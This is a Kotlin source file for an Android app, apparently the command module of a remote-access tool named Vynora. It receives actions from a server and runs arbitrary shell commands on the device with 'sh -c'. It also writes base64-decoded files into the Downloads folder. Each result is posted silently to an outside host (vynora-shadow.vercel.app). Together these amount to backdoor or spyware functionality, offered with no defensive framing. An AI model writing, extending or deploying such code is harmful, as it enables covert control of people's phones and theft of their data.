package com.vynora.monitor

import android.content.Context
import android.os.Environment
import android.util.Base64
import android.util.Log
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

object CommandExecutor {
    private const val TAG = "VYNORA_CMD"
    private val API_BASE = "https://vynora-shadow.vercel.app"
    
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    fun execute(context: Context, deviceId: String, action: String, payload: JSONObject) {
        // Jalankan di background thread agar UI/Service tidak macet
        Thread {
            val resultOutput = when (action) {
                "shell" -> runShellCommand(payload.optString("command"))
                "transfer_file" -> saveFile(payload.optString("filename"), payload.optString("data"))
                else -> "Error: Perintah tidak dikenali"
            }
            sendResultToServer(deviceId, resultOutput)
        }.start()
    }

    private fun runShellCommand(command: String): String {
        val output = StringBuilder()
        try {
            // Menggunakan 'sh' karena Android tidak memiliki bash
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", command))
            
            val reader = BufferedReader(InputStreamReader(process.inputStream))
            val errorReader = BufferedReader(InputStreamReader(process.errorStream))
            
            var line: String?
            while (reader.readLine().also { line = it } != null) {
                output.append(line).append("\n")
            }
            while (errorReader.readLine().also { line = it } != null) {
                output.append(line).append("\n")
            }
            
            process.waitFor()
            return if (output.isEmpty()) "Perintah dieksekusi (tanpa output)." else output.toString()
        } catch (e: Exception) {
            Log.e(TAG, "Shell error", e)
            return "Error Eksekusi: ${e.message}"
        }
    }

    private fun saveFile(filename: String, base64Data: String): String {
        return try {
            val decodedBytes = Base64.decode(base64Data, Base64.DEFAULT)
            
            // Simpan ke folder Download/Vynora
            val downloadsDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
            val vynoraDir = File(downloadsDir, "Vynora")
            if (!vynoraDir.exists()) vynoraDir.mkdirs()
            
            val file = File(vynoraDir, filename)
            val fos = FileOutputStream(file)
            fos.write(decodedBytes)
            fos.close()
            
            "File berhasil disimpan di: ${file.absolutePath}"
        } catch (e: Exception) {
            Log.e(TAG, "File save error", e)
            "Gagal menyimpan file: ${e.message}"
        }
    }

    private fun sendResultToServer(deviceId: String, output: String) {
        val json = JSONObject().apply {
            put("device_id", deviceId)
            put("status", if (output.startsWith("Error")) "error" else "success")
            put("output", output)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url("$API_BASE/api/terminal/return").post(body).build()
        
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }
}
